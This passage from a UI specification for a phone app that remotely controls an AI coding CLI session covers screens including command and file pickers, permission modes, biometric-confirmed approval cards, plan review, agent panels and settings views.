  SC-15 with Snackbar "Folder trusted"; "No" → back to the project, nothing started.
- Layout: C bottom sheet; M/E/L dialog; on E the Terminal opens as S beside Chat.

**SC-14 · New session · S · M1 · proto-chat**
- Purpose: composer-first start. Stories: US-030, US-033 (M2 model chip).
- Entry: SC-11 New session; SC-09 empty state and the header "＋" (Ctrl+N); SC-09 project group ⋯ › New session here /
  "New session in folder…" (after SC-12); the wizard's Done step (7) ready list (brief §13 I4).
- Content: project chip (alias + computer; tap = SC-76), prompt field (initial focus, no length limit, DEC-150; placeholder "What should it work
  on?"), optional name field (collapsed "Name (optional)"), model chip (M2), **Start** (primary). After Start: SC-15
  opens with the user bubble "Sending" → "Working" within 5 s simulated (P-19).
- Layout: C full screen; M capped 720; E/L inside D of the project detail; TT prompt field lower half.
- States: offline: "Will start when connected" outbox (flow 3.2); error "Could not start: `claude` not found" +
  **Run check**; trust needed → SC-13.

**SC-21 · Mention a file (@) · Picker · M1 · proto-chat**
- Brief §16 L, §27. A **picker** (`Fam.ui.picker`, §0.6): a centred popup modal at every size with a pinned filter field.
  Typing `@` or **Mention @** in the composer's `+` menu opens a fuzzy file search over the **session's own folder** and the folders added to it, never the
  folders around them (US-031.1, DEC-197): each row has its file or folder icon, the name and the muted folder path relative to that root. Files opened on this
  phone come first, the last one on top; then what is near, folders before files, by name; dot files last. Never listed: a parent folder, a path on the deny
  list, dependencies, version control, build output and caches. A link is listed with its own icon and never entered. An added folder's file is shown under that folder's name and written with its full path. Selecting inserts `@src/app.ts ` as text; a path with a space or tab is inserted quoted as `@"my docs/a b.txt"` (the CLI reads it as one mention), a path
  that contains a double quote cannot be quoted and is inserted as the plain absolute path (session folder + path) (H-16, US-031.2); a sent bubble draws `@"…"` as one path button. One-line 32 / 40 dp rows with Material Icon Theme icons.
  Arrows + Enter, Esc closes. States: loading "Listing files…", empty "No file matches".

**SC-22 · Command menu (`/`) · Picker, 520 px · M2 · proto-chat (b20)**
- Brief §25 T1 (owner 04:20-04:31: the extension's `/` menu "Filter commands…"), §27 (picker rules; **overrides T1's anchored
  popover**). Rebuilt from the old command palette. Clean room: built from the observed UI, our own wording, no "Claude" in
  labels. Source header: `js/screens/SC-22.js`.
- Opened by the composer's `/` button, by typing `/` at the start of the box, and by Ctrl/Cmd+K with a keyboard.
- **`/btw` (OF2)**: typing `btw` or `/btw` in the filter shows a top row **Side question** (hint `/btw`); with text after it ("btw which file?") the row
  reads **Ask: which file?** (hint "Not added to the conversation") and opens SC-99 with that question asked at once (Enter on the filter does the same).
- Layout: a centred popup modal (`Fam.ui.picker`, `size: 'md'` = 520 px; width min(100 % − 32 px, 520 px); max height
  min(70 %, 560 px)); the filter field is pinned on top ("Search commands…", DEC-145; the old text was quoted from the reference UI, autofocus with a keyboard, none on touch); **the
  list is the only scroller** (no nested scroll, no visible scrollbar). Rows are one line (32 dp, 40 dp on touch): icon ·
  label · muted hint · right-side control (a value, a switch, a slider or ›). Every row and every section header has an icon.
- Sections and rows (each does something real in the prototype):
  | Section | Rows |
  |---|---|
  | Context | Attach file (phone storage, existing flow) · Mention a file from this project (SC-21) |
  | Session | Rewind (code and conversation; every message, 50 at a time with **Show 50 more**, the filter looks through all; a pick asks the rewind question) · Bookmarks (SC-86, this session first) · Export session (SC-87) · **Side question** (SC-99, hint "/btw", OF2) · **Decisions** (SC-102; hint "{n} waiting", "{m} decided" or "None"; always reachable, DEC-153) · **Shell command** (hint "! runs a command on <computer>"; closes the menu and enters Shell state; disabled with the reason where Send is refused) · Compact conversation (hint "62 % of context used", SC-88) · Clear and start fresh (`/clear`, one confirmation) · Agents (hint "N running", SC-85) · Workflow runs (hint "1 running", SC-85 scrolled to Workflows) |
  | Model | Model (value on the right, SC-23) · Effort (inline 5-step slider, value in the label) · Fast mode (switch) · Fall back when a message is flagged (switch) |
  | Customize | MCP servers (SC-89) · Plugins (SC-90) · Slash commands (the session's commands list) · Hooks (SC-91) · Instructions (SC-92, CLAUDE.md files) · Memory (SC-92) · Output style (SC-93) · Permission rules (SC-94) · Sandbox (SC-95) · Open in Terminal (switches the view) |
  | Settings | App settings · Focus view (switch, hint "Collapse tool calls", default off) |
  | Account | Usage (SC-96). No sign-in, switch-account or sign-out rows: Familiar never offers a login (project rule); a muted line reads "Sign-in is managed by claude on the computer · Open Terminal" |
  | Support | Status (SC-97) · Help docs · Report a problem (SC-81) · footer "Familiar 0.1.0 · claude 2.5.3" |
- Filtering matches labels, hints and the session's slash commands, shown as a "Commands" section while filtering (source is
  muted text such as "Built-in", "Project", "Skill"; no tag boxes). ↑ / ↓, Enter, Esc; the highlight follows the pointer; the
  active row has a 1 px focus outline. **Slash commands** (US-226, DEC-192; lib `files-17`): the word at the right says what a command does: **Opens
  here** (a view or control of the phone), **Terminal** (SC-107 says why, then Open Terminal; `/cd` switches to SC-16), else its source, and it goes into the composer
  box. Sending such a command by itself from the box does the same and sends nothing; with an argument, a file or a picture, or when the table does not
  know it, or when the project or a skill has a command of that name, it is sent as typed. /rewind, /checkpoint, /undo → the message list; /model, /effort →
  SC-23; /fast, /focus, /help → this menu, filtered; /resume → SC-104; /agents, /tasks → SC-85; /context → SC-88; /diff → SC-62; /export → SC-87; /add-dir →
  SC-12; /usage, /cost, /stats → SC-96; /status → SC-97; /permissions → SC-94; /memory → SC-92; /mcp → SC-89; /hooks → SC-91; /autocompact, /config, /copy → SC-107. A row that opens another screen hides this menu while that screen is open and shows it again when the
  screen closes with its back button.

**SC-107 · Command view · Picker, 520 px · M2 · frontend (parity batch C; US-226, DEC-192)**
- What a slash command shows when no other screen has it; the title is the command ("/config"). From the menu it has a back button; from the box it has none.
- **/autocompact**: "Compacts by itself at" with the window (Auto or a size) and the context used, then the sizes the CLI takes: Auto, 100k, 200k, 400k, 600k,
  800k, 1M. A tap runs `/autocompact <size>` in the session: "Saving..." · "Saved" · "Could not save." (the old one stays); not connected or a read-only session: off,
  with the reason.
- **/config**: the settings files of the session (user, project, local), read only. A key whose value is a switch, a size or a name shows it, every other key reads
  "Set, not shown": the computer leaves the value out, so it never reaches the phone. "This file cannot be read" · "No settings files yet." · **Edit in settings file**.
- **/copy**: where the copy buttons are. **A command of the terminal** (/theme, /login, /plugin, ...): one sentence why, then **Open Terminal**; it offers no sign-in.
- Before the session has started: "This chat has not started yet. Use it again once it has." (/agents, /tasks, /diff, /export, /add-dir).

**SC-108 · Approvals · Popover · M1 · frontend (parity batch D1; US-038, US-187, DEC-194)**
- Opened from the Approvals button of the composer (or its row in the ⋮). An anchored popover at every size, title "Approvals". It holds what needs no answer:
  the sentence "No approvals needed in this mode" with an info glyph, only in the modes that ask for nothing (Auto, Bypass permissions; Ask before edits, Edit
  automatically and Plan mode have none), then every closed request of the session, the newest first: the title of the card, the outcome ("Allowed by you at
  14:03", "Answered on Studio desktop", "Timed out. Answer it in the Terminal." with **Open Terminal**, "No longer needed. The agent moved on.") and **Show
  details** (the whole input, hidden characters written out). Empty: "No answered requests yet". Opening it marks all as seen; it follows the session while
  open. Esc, a tap outside and Back close it and give the focus back to the button. SC-61 stays the history across sessions.

**SC-23 · Model and effort picker · Picker · M2 · proto-chat**
- Brief §16 L, §25 T1, §27. Opened from the composer's model · effort item, from the Command menu's Model row, or `/model`. A
  **picker** (centred popup modal, one-line rows, a check on the current choice) with two sections: **Model** (seed "Opus
  5.5" / "Sonnet 5.5" / "Haiku 5.5") and **Effort** (Low / Medium / High / Extra high; the Command menu also has a 5-step
  slider); the picker lists only these. The names are the CLI-reported model names, data and not our branding. Sends
  `/model <name>` as a system row "Model set to Sonnet 5.5". **Effort** (US-033.2, DEC-195): the chosen level stays under the thumb and reads "High, applying…"
  (or "High, queued") here, in the composer and in the Command menu until the CLI took it, whatever else changes meanwhile; then the row "Effort set to High",
  during a turn with "It applies from your next message; the running turn keeps the old level." Icon on every row (`memory` for model, `speed` for effort).

**SC-64 · Permission mode · Sh / menu · M2 · proto-chat**
- Brief §8, §9 (owner decision, 2026-12-21: "tergantung sesi itu, mobile ini kan remote version. jngan ada batasan"), §10,
  §16 L. This reverses the earlier "bypass is never offered" rule (P9, SR-18, US-102).
- Stories: US-129 (indicator, M1), US-102 (switch, M2).
- **Rule**: the phone is a remote. It offers exactly the permission modes the session itself allows and adds no
  restriction of its own. Each seeded session carries `permissionModes` (§F.3).
- **Mode picker**: opened from the composer's mode item (icon + word; icon only when short or below 400 dp). Listed in CLI
  order **Ask before edits** (default, `shield`) → **Edit automatically** (acceptEdits, `edit`) → **Plan** (`checklist`) →
  **Auto** (`rocket` / Material `rocket_launch`) → **Bypass permissions** (`unlock` / Material `lock_open`, one-line effect "Runs
  every tool without asking. No approval cards will appear."). Only the session's `permissionModes` are listed, in the
  menu and in Shift+Tab cycling alike. The current mode is checked (a check icon, no radio circles); each row is ONE line
  (icon · label · muted effect, ellipsized, the full effect in the tooltip; brief §27 forbids two-line descriptions). The mode
  list is data-driven. A **picker**: a centred popup modal at every window size (replaces "anchored popover upward or bottom
  sheet").
- **Switching**: default and Plan: no confirmation. Edit automatically, Auto and Bypass: **one** confirmation dialog naming
  the effect (e.g. "Change to Edit automatically? The agent will edit files without asking."), and **no biometric** (brief
  §10; the owner's "no restrictions"). Approval cards keep the biometric on every approval (SC-73, US-035).
- **While in bypass**: the mode item shows `unlock` + "Bypass" in `--fam-warning` text, the composer box border takes the
  danger colour, and the session row shows "Bypass" on line 2. Nothing else is blocked. SC-64 shows no read-only warning
  for a bypass session; bypass is an ordinary selectable mode.
- Auto uses `rocket` because `zap` is not in codicons 0.0.46 (brief §10); under the Material mapping it is `rocket_launch`.

**SC-24 · Permission card (inline + full detail) · Card + S · M1 · proto-chat**
- Purpose: approve or deny exactly what the agent wants to run. Stories: US-034, US-035, US-038, US-135, US-054 (Open
  target).
- Brief §17 M2 (compact card), §22 Q; needs-you colour: DEC-165.
- Inline card (in transcript and as the sticky bar target), one-line header: the type icon (`shield`, input yellow) and the title
  "Run: npm test" (tool + short target). The computer and project are omitted in the session view; they appear only when
  the card is shown outside its session (the SC-09 hero or a notification). No "Screenshots blocked" chip (protection stays
  silent; at most a 12 px `lock` icon in the card's ⋯ details). The **full** command, verbatim, in a mono block, max 6 lines
  then "Show all" inline (never truncated in the full detail); control and bidi characters shown as visible escapes
  (`\u202E` in an orange outlined token); the agent's description labelled "Written by the agent"; risk hints
  ("Deletes files", "Uses the network", "Outside the project") as one muted text line, since they carry a decision [the brief
  does not say whether they stay; kept as a line, not chips]. Edits show a diff. Border 1 px neutral; no red or orange
  border, no tint; a failed card shows a red left icon only.
- **Sub-agent** (DEC-175, US-209): a request of a sub-agent carries one muted line under its title, "From sub-agent {name}" (name verbatim, hidden characters
  escaped), also in its announcement; a request of the main session has no such line. Script IS-21.
- **Answer in chat** (DEC-175): on by default (Settings › Privacy and security › Approvals, "Answer approvals and prompts in chat"). Off: every card that would
  answer shows "Answering in chat is off. Answer in Terminal." and **Open Terminal** only, and nothing answers, a notification Deny included.
- Actions, one row: `[Deny] [Allow once]` as **the decision pair** (§0.6): both text only, **no icon on either**, the same height (32 dp, 48 dp hit), font
  size, weight and line height, the same 8 px radius and the same width; Deny is the outlined one and Allow once the filled one, that is the only
  difference. Allow once asks for the biometric (SC-73) every time, US-035; never default focus. **Deny** opens an optional reason field "Tell it why (optional)". More choices ("Always allow…" SC-25, "Deny with
  reason…") are under the card's ⋯; "Always allow…" is shown disabled with "Coming later" in M1/M2 and enabled in the Later
  preview toggle. No swipe-to-approve. Tab + Enter only.
- Lifecycle states (US-038): Pending · Sending ("Sending your answer…") · Answered here ("Allowed by you at 14:03") ·
  Answered on computer ("Answered on Studio desktop") · Expired ("Timed out. Answer it in the Terminal." + **Open
  Terminal**) · Failed to send ("Not sent" + **Retry**). A card that is over leaves the chat for the Approvals popup (SC-108), one block with its outcome and
  **Show details**; in the full detail (S) it stays as it is until the pane is closed.
- Full detail: C full screen; M side sheet; E/L S pane; TT buttons in the lower half, never on the fold.
- Keyboard: initial focus on the command block (scrollable, focusable); Tab → Deny → Allow once.

**SC-25 · Always allow (rule confirm) · Sh (dialog) · Later · proto-chat**
- Shows the exact rule `Bash(npm run build:*)`, where it is saved ("This session only"), **Cancel** initial focus,
  **Always allow** → biometric. Stories: US-119 (Later). Shown only with the panel's "Show Later features" on.

**SC-26 · Question card · Card · M1 · proto-chat**
- Brief §17 M2. Stories: US-036, US-038. One-line header "? Which strategy for the invoices migration?" with ⋯ (the question
  is the title; no "Has a question" heading, no avatar chip, no screenshots chip). Options as 36 dp rows, radio (single) or
  checkboxes (multi, 16 px glyph). Tapping an option selects it; **Submit** is enabled only then. "Other…" is a row that turns
  into an inline 36 dp text field in place (no always-visible label or textarea). One row `[Skip] [Submit]`, Submit →
  biometric (signed answer) → Sending → Answered here. Arrows choose, Space toggles, Enter submits. Border 1 px neutral (never
  red). TT: choices in the lower half.

**SC-27 · Plan review · S · M1 · proto-chat**
- Brief §17 M2. Stories: US-037, US-038, US-207 (DEC-176). Inline card: title "Plan ready: 6 steps" + the first 3 lines + **Open plan** +
  `[Keep planning] [Approve]`; the ⋯ menu has **Approve, use auto mode**. Full view: the Markdown plan, the comments, then **Comment**, a
  **General note (optional)** field, **Message to send** (a disclosure with the exact text, shown once something is written), `[Keep planning | Send feedback]
  [Approve, ask before edits]` and **Approve, use auto mode** (second choice; absent when the session does not offer auto mode).
- **Comments**: select text in the plan (the last selection is remembered) and tap **Comment**; on a keyboard or TalkBack the plan is one tab stop, Up and Down
  move between its lines and Enter comments the line in focus; **Comment** with nothing picked says so. The form shows the excerpt and one field
  (**Add comment** / **Save comment**, Cancel, Esc). Each comment lists its excerpt and text with **Edit** and **Remove**; "Comments: n".
- **Send feedback** denies with the message familiar-vscode builds: "Feedback on the plan (keep planning, revise it and present it again):", the comments
  numbered in the order of the text they quote as "On:\n> excerpt\n\ncomment", then "General note:\n{note}" when written; control, bidi and zero-width
  characters are removed from what the user typed. It needs the biometric (US-037.3), as does inline feedback with words; **Keep planning** with nothing
  written is a plain deny without one. Enter in a note or a comment never answers the card (US-037.4).
- **Approve** mirrors the CLI dialog, and **every approval states its mode**: "ask before edits" (the card's plain **Approve** too) leaves the session in the
  default mode, also when it was in auto or accept-edits mode; **use auto mode** in auto. A changed mode shows the system row "Permission mode: …". Both need the
  biometric. Auto mode is offered by the hook card only, never by a prompt card.
- Layout: C full screen; M full screen capped; E/L plan in the support pane (70/30, plan 70), Chat visible when both fit,
  else it replaces the chat; TT plan upper, buttons lower.

**SC-28 · Needs-terminal card · Card · M1 · proto-chat**
- Brief §17 M2. Stories: US-039. One-line card "This question can only be answered in the Terminal" + **Open Terminal**
  (E/L opens the Terminal in the support pane).
- **Setup gates and TUI pages** (H-07, US-192, DEC-162; familiar-vscode D-9b O-2 and O-3): a gate that exists before a session does, and an interactive
  page open on the computer, get this card **named for the step**, with only the actions that need no keystroke. Titles: "Workspace trust is waiting on the
  computer" (sentence: "The computer asks whether you trust {folder}. Answer it in the Terminal; you come back to the chat after."), "First-run setup is
  waiting on the computer", "The API key question is waiting on the computer" ("Familiar never reads or shows the key."), "Sign-in is waiting on the
  computer" ("Familiar never handles sign-in."), and for a page "{The Config page} is open on the computer" with a **read-only copy** of its lines (plain
  monospace text, `<pre>`, focusable, scrolls inside itself, max 40 % of the window height; control and bidi characters made visible).
  Actions: **Open Terminal** (filled, initial focus, opens SC-16 for the session) and **Details** (text button; a dialog with Step, Folder or Page,
  "What Familiar does: Nothing is sent from this phone for this step.", and why). The card is a Needs-you item like any needs-terminal card. Scripts IS-18u,
  IS-18f, IS-18k, IS-18l, IS-18p show them. A workspace-trust screen that is recognised is answered in the chat instead (below); its Details says one key is
  sent only after a tap and a fingerprint.
- **The CLI's prompts answered in chat** (US-205, US-206, DEC-174; decided by the owner, option B; `js/lib/system-11.js`, card kind `confirm`). Only a
  **recognised** prompt has buttons:

  | Prompt | Card title | Shown verbatim | Buttons (each one a key) | Terminal only |
  |---|---|---|---|---|
  | Workspace trust | Trust this folder? | the folder | No, exit · Yes, proceed | |
  | New MCP server | Use a new MCP server? | the server name | Continue without using this MCP server · Use this MCP server | all future servers |
  | Sandbox network | Allow a network connection? | the host | No · Yes | don't ask again |
  | Permission (no hook card) | Permission prompt on the computer | the whole command of the unresolved call | No · Yes | don't ask again |
  | Plan (no hook card) | Plan approval on the computer | the whole plan | Yes, manually approve edits | auto mode, text input |
  | Question (no hook card) | the question | the question | its options | free text |

  A new MCP server also shows its **command or URL from the configuration of the session's own project** (its `.mcp.json`), and "Use this MCP server" has a
  button only when that project defines the name **exactly once**. A server of the same name set up for the computer or the user never stands in for it:
  with no project definition the command is unknown ("No command for this name in the project's configuration.") and only "Continue without using this
  MCP server" and Open Terminal show; with two or more the card says so and offers the same; a same-named server elsewhere with **another command**, or with
  **no command** ("its command is not known"), has a warning row. The card's fingerprint holds the project id, the scope, the command and the warnings,
  so a change of any of them is another card, also right before the key.
  A server or host name with letters outside ASCII, a punycode host, or a server name that looks like a configured one has a warning row.

  Rules: (1) the CLI version is on the signed list and the bottom rows of the screen are exactly that prompt (rule line, texts, option numbers 1..n and labels,
  footer), and the prompt has an instance id (the tool_use id; for trust, MCP and network the host's request id or screen generation), which the card's
  fingerprint holds, so an identical prompt that follows gets no key; anything else is "A dialog is open on the computer" / "Answer in Terminal." with **Open Terminal** only, and **no key is ever sent**; (2) nothing
  without a tap and a biometric, for a refusal too: **the fingerprint or face itself, never the device PIN**, on a prompt that says "Sends option {n},
  "{label}""; (3) the screen is read again right before the key: changed, the card shows the new prompt and "This prompt
  changed. Nothing was sent."; gone, "No longer waiting. Nothing was sent."; (4) one key, the number the tapped label has in that read; never Enter, never
  typed text; (5) no button grants beyond this request except trust and MCP, which the CLI remembers and the card says so; (6) no button while another
  request of the session is open, offline, or with "Answer in chat" off; a failed send needs a new biometric on Retry. Control and bidi characters of the
  folder, server, host or command are shown as escapes with a count. The screen layouts in the prototype are placeholders: the shipped table holds only the
  screens SPK-56 records. **Required in the app and not simulated here** (DEC-174, TE-205): the rendered screen grid only (never raw bytes or scrollback), with
  its attributes, cursor row and visibility; `agents --json` `waitingFor` of the same kind as the recognised prompt; a signed answer bound to the instance and
  checked by the host gateway in the step that writes; no Retry when delivery is unknown; a trust folder equal to the session's folder. Scripts IS-18 (trust), IS-18u (trust in an unknown layout: the needs-terminal gate card), IS-22 (MCP), IS-23 (network), IS-24
  (unrecognised), IS-25 (permission on a computer without the hook).
- **Waiting dialog and missing cards** (US-206): a session the CLI reports as waiting on a dialog (`waitingFor: "dialog open"`) gets the card, never "Working";
  the card closes when the dialog leaves ("Answered on {computer}"). Where the computer has no hook package, a dialog card, and a permission, plan or
  question prompt card, say "Cards are not set up on {computer}, so approvals, questions and plans wait in the Terminal." with **Set up cards** (SC-08).

**SC-61 · Approval history · S · M1 · proto-chat**
- Stories: US-040. Entry: Settings › Privacy and security › Approval history; session app bar ⋮ › Approval history (brief
  §7.3). List newest first: decision (`pass` Allowed / `circle-slash` Denied / `comment` Answered), tool, first
  line of the input, session, computer, local time with offset; tap expands the full input. Cap 10,000 entries
  (P-06). States: empty "No approvals yet"; content. Local only, works offline.

**SC-85 · Agents panel · Picker-style popup modal · M1 · proto-chat (b09, chat-10)**
- Brief §15 K2-K4 (origin: owner 03:42, "informasi tool calls dan agents"), **rebuilt by §30** (owner 04:55: "informasi aktif
  agents ada berapa juga saya perlu"; decision #53), §31, §21 P4. Formerly "Session activity". It makes US-024 "subagent
  drill-down" (planned Later) in scope. Clean room: built from the observed UI, our wording.
- Purpose: show every agent of the session, how many are active, background tasks and workflow runs.
- **Live count, always visible**: the composer's agents chip (§SC-15). The session row's line 3 keeps "· N agents".
- Entry: tap the agents chip; the working line's ›; the Command menu rows "Agents" (hint "N running") and "Workflow runs"
  (scrolls to Workflows); tap an agent row in the transcript (opens its drill-down).
- Layout: a centred popup modal like the pickers (§27): 520 px on wide windows, phone width − 32 px, max height 80 %, **ONE
  scroller**. In tabletop it can fill the lower half under the composer (§21 P4) as compact rows.
- Header: "Agents" + a count line ("14 agents, 3 running, 1 background task"; the main agent is not counted; finished and stopped tasks are not counted;
  a task counts while its computer is connected).
- **Workflows** section above the tree (§31): each run is one line (name, running / done agents, elapsed, ›
  to SC-98; phase and tokens in its title); agents that belong to a run are grouped under it, not repeated.
- **Tree**: the main session row (model · tokens in context) and its subagents indented under a thin rule. **One line a row** (US-209): status icon (§D.2: its
  status with the session's place and fork) · title · elapsed · ›; the state word, the current action and the tokens are in the row's accessible name and in
  its title (long press). Running rows first, then failed, stopped and no-result ones; done ones fold behind **"{n} done"**. **Honest states (H-10, US-185)**:
  a row says Running only on evidence (here: the session works on a connected computer); an agent that claims Running without it reads "No result".
- **Background tasks** section: one line a task: status icon, a **shell icon** (named "Shell", never the word on screen), command, elapsed, ›.
- **Agent drill-down** (same modal, ‹ back): the title; "Working · 1h 52m · 608.9k tokens"; "general-purpose · Sonnet 5.5 ·
  background"; **Prompt** (collapsed; mono; one scroller); "Tool calls (N of M)" as one-line rows with state dots and "Show
  all"; actions **Open transcript** (a read-only transcript of that agent) and **Stop agent** (one confirmation). **Shell task
  drill-down**: "Running · shell · 2h 3m", Output (mono, live tail), **Stop**.
- Formats: `Fam.format.duration`, `Fam.format.tokens`.
- States: empty "No agents yet" (idle session that never ran one; the chip is hidden then); content; offline: last known with
  stamp; std.
- Keyboard: initial focus on the first row; Esc closes (or goes back from a drill-down).
- Seed: §F.5 and §F.10 (s01 carries real tool_use / tool_result pairs, two Task subagents and a workflow run).
- Plan note (brief §30, for plan-tl): per-agent stop and per-agent transcript depend on what the user's `claude` exposes on the
  computer; the prototype shows the intended UX and the plan must keep it behind a spike.

**Command-menu destinations, SC-86..SC-98 (brief §25 T1-T3, §30, §31).** Each is reached from the Command menu (SC-22), which
hides while it is open and returns on its back button. All are **centred popup modals** by the §0.6 picker rules unless a
line says otherwise (SC-88 is a small popover; SC-89..SC-97 are bottom sheets on phone and dialogs from 600 dp per their
headers); one scroller each, one-line rows with a leading icon, formats through `Fam.format`. Clean room: our wording. Stories:
US-143..US-148 (plan-tl, mapping in `docs/plan/05-stories.md`); they come from owner addenda T, Y and Z. Source headers: `js/screens/SC-86.js` .. `SC-98.js`. They share
`chat-14` (data and actions) and `Fam.lib.chat.cmdSheet`. Param on all: `sessionId`.

**SC-86 · Bookmarks · Picker · M2 · proto-chat (b20)**
- Brief §25 T5, T1; **rebuilt by owner feedback 2026-12-22 (OF1)**: the list of responses saved with the bookmark button, reachable from the
  session and from anywhere. Lib `chat-15` (`bookmarks.rows / restore / open / stampOf`), source `js/screens/SC-86.js`. Phone-local only (DEC-109):
  a bookmark is `{sessionId, entryId, savedAt}` and **no message text is stored**; the text is resolved from the transcript when the list opens.
- Entry points (owner feedback 2026-12-22, OF5: "where can I see my bookmarks?", so there are five, all opening this same list): the **Bookmarks control
  of the sidebar** (header on compact and in the drawer, search row from 840 dp, rail when collapsed; global, with a muted count, SC-09), the **session app bar
  ⋮ > Bookmarks** (starts on "This session", one-tap switch to "All sessions"), the snackbar **Saved to Bookmarks · View** that follows bookmarking a
  response (this session), the Command menu > Session > Bookmarks (this session) and the Sessions View menu > Bookmarks (global). The toggle itself sits
  under every finished response (SC-15 response actions).
- Layout: a centred popup modal of the picker family (§0.6); title row (icon, "Bookmarks", and, when opened from a session, a compact
  **Show: This session / All sessions** dropdown); **the list is the only scroller**. Sorted **newest saved first** (`savedAt`).
- Row (one line + one muted line, 36-40 dp): bookmark icon · **first line of the response** (Markdown marks stripped, 120 characters) ·
  muted "<session title> · <time of the response>" (hh:mm today, yyyy-mm-dd hh:mm on another day; the session title shrinks first) · an end
  **×** "Remove bookmark: <first line>". Tap = close the dialog, open that session and scroll to the response, highlighted for 1.5 s (store flag
  `ui.chatJump`, the same path as a message-search hit; earlier items are loaded when the response is older than the window).
- **Response no longer available** (the transcript no longer has the entry, e.g. after a rewind or a cleanup): the row reads that, in muted text
  with an info icon, still shows its session and the time it was saved, still opens the session (without a jump) and can be removed. A bookmark of a
  deleted session reads "Session no longer available", cannot be opened and can be removed.
- **Remove** = a snackbar "Bookmark removed" with **Undo**; Undo restores it with its original time, so it returns to the same place. Focus moves to
  the row that took its place. Without Undo it stays removed.
- States: content; empty "No saved responses" / "Tap the bookmark under a response to keep it here." (global); in a session scope with none saved
  there: "No saved responses in this session" and, when other sessions have some, **Show all sessions**. No count limit: nothing is dropped (DEC-150).
- Keyboard: Esc closes; rows and × are buttons; the dropdown opens with Arrow Down. Seed: §F.10.

**SC-87 · Export session · Picker · M2 · proto-chat (b20)**
- Brief §25 T1, §35 decision #71. The session as plain text. **Two actions only**: **Copy as text** and **Save as .md** (the
  system save picker, a download named after the session). **No Share** (plan P10, DEC-14). Shows the size with `Fam.format.bytes`.

**SC-88 · Context window usage · Popover · M2 · proto-chat (b07b)**
- Brief §25 T2-T3. A small anchored popover opened from the composer's context ring, the composer ⋮ menu and the Command menu row.
  Content: "62 % of context used · 620k of 1M tokens", one thin 4 px bar in the colour of the pie, from 80 % the line "The context is filling up." and from 95 %
  "The context is almost full." (DEC-190: in words, not in colour), "Context window: 1M tokens" (the session's own window, 1M on the seeded models; real CLI 2.1.348, SPK-43: the window is per model and the CLI compacts by itself at the start of a turn, so there is no "auto-compacts at" figure), and one action **Compact now**
  (while a turn runs or a card waits the line under it reads "Compacts when this turn ends.", or "Compacts after the queued
  messages are sent or removed." with messages ahead, and the tap holds it; off, with the
  reason, when the session is read-only or not connected, or while one is already held). It redraws with the store. **Compact now**
  runs the compaction turn of SC-15; the ring then drops to the new share and the transcript gets the divider of US-218.

**SC-104 · Chat history and Previous prompts · Sheet (bottom sheet, dialog from 600 dp, side sheet from 840 dp) · M2 · frontend (parity batch B4; US-214, US-215)**
- "Search this chat"; a count line ("2 messages"). Empty query: your messages newest first (first line, at most two drawn lines),
  a picture mark, time (HH:mm today, else the age; full date and time on hover). With words: messages of both sides that hold every
  word, case and accents aside, each with "You" or "AI", a snippet around the first hit and the words marked. Thoughts, tool input
  and output, shell records, errors and compaction summaries are never searched.
- A tap closes the sheet, scrolls the chat to the message (drawn first when it is further up), tints it 1.5 s and focuses it.
- Pages of 50 with **Show more**, no cap. **Recall form** ("Previous prompts"): your messages only; a tap closes with the text for
  the box. It reads the phone's copy, so it needs no computer.
- States: "Loading..." · "No messages yet." · "No matches." · "The chat could not be read." · "Needs a connection to <computer>."
  (history only). Keyboard: Down and Up walk the rows, Enter in the box takes the first; on a touch phone the box is not focused
  first, so the keyboard does not cover the list.

**SC-105 · Cache lifetime · Popover · M2 · frontend (parity batch B4; US-219, DEC-185)**
- From the cache clock. Two-part control "5 min | 1 hour", the current one marked with a check and `aria-pressed` (the chosen
  setting, else what the last reply used). A choice writes the CLI's `promptCacheTtl` user setting (CLI 2.1.242 or later).
- States: "Saving..." · "Saved" · "Could not save." (the old choice stays) · not connected (both off, "Needs a connection to
  <computer>."). Note: "Applies from the next request, in every session on <computer>.". Not simulated: a locked environment
  variable and a CLI that is too old (US-219.3).

**SC-106 · Manage directory · Dialog · M2 · frontend (parity batch B4; US-216, DEC-182)**
- "Primary" (the session's directory) · "Added in this session" (`/add-dir`, or kept by a move) · "From settings"
  (`permissions.additionalDirectories` of the computer); "None" for an empty one. It follows changes. Note "To remove a
  directory, run /permissions in the terminal." and **Open Terminal**. Offline: the last read, said so.

**SC-89 · MCP servers · Sh · M2 · proto-chat (b21)**
- Brief §25 T1 (Customize). One row per server of the computer's `claude` configuration: transport and status dot. There is no tool
  count and no expandable tool list: only the `/mcp` modal has them (SPK-42, 2026-12-21). A switch enables or disables the server
  (`/mcp enable|disable`); a failed server offers **Reconnect** (`/mcp reconnect`; it connects on the second try).

**SC-90 · Plugins · Sh · M2 · proto-chat (b21)**
- Brief §25 T1. Installed plugins: name, version, source and an enabled switch; tap expands the description. Installing is done in
  the computer's terminal (a muted line says so).

**SC-91 · Hooks · Sh · M2 · proto-chat (b21)**
- Brief §25 T1. Hooks of the computer's configuration grouped by event, each with its matcher and command, **read-only**: claude has
  no documented way to switch off one hook (`disableAllHooks` is all-or-nothing and would kill Familiar's hook; SPK-46), so no row has
  a switch. Familiar's own hook stays as an information row, marked "Familiar" with a `lock` icon ("Required for approvals; cannot
  be removed"). User-scope hooks are listed the same way, read-only.

**SC-92 · Instructions and memory · Sh · M2 · proto-chat (b21)**
- Brief §25 T1. Two groups from the computer: the instruction files (CLAUDE.md of the user, the project and local) and the
  project's memory files, with path and size. Param `group?` (`instructions` or `memory`) scrolls to one. A tap on a project or local
  file closes the sheet and opens it in SC-31 (where Edit is offered). The user's CLAUDE.md lives in the config folder (SR-19): it
  shows path and size only, read-only, with no tap and no chevron.

**SC-93 · Output style · Picker · M2 · proto-chat (b21)**
- Brief §25 T1, §27. A compact centred popup: one line per style (icon, label, muted one-line description, a check on the current
  style). The title reads "Output style, this project (local)": claude's `/output-style` persists to `.claude/settings.local.json`, so
  a choice applies to every session of this project, not to this session only (SPK-46). It closes on a choice. Styles: Default,
  Explanatory, Learning and one custom.

**SC-94 · Permission rules · Sh · M2 · proto-chat (b21)**
- Brief §25 T1. View only: the allow, ask and deny rules of the computer's `claude` settings with their scope (user, project,
  local), filterable by scope. User-scope rows are read-only like every row: **Edit in settings file** opens the project's
  `.claude/settings.json` in the editor (SC-32), never the user's config folder. Familiar never adds a rule on its own (project rule).

**SC-95 · Sandbox · Sh · M2 · proto-chat (b21)**
- Brief §25 T1. Whether the sandbox is on for this computer, its allowed write paths and its network allow-list. The switch asks for
  one confirmation ("Turn the sandbox on?" / "Turn the sandbox off?", danger tone for off), then applies to the computer.

**SC-96 · Usage · Sh · M2 · proto-chat (b21)**
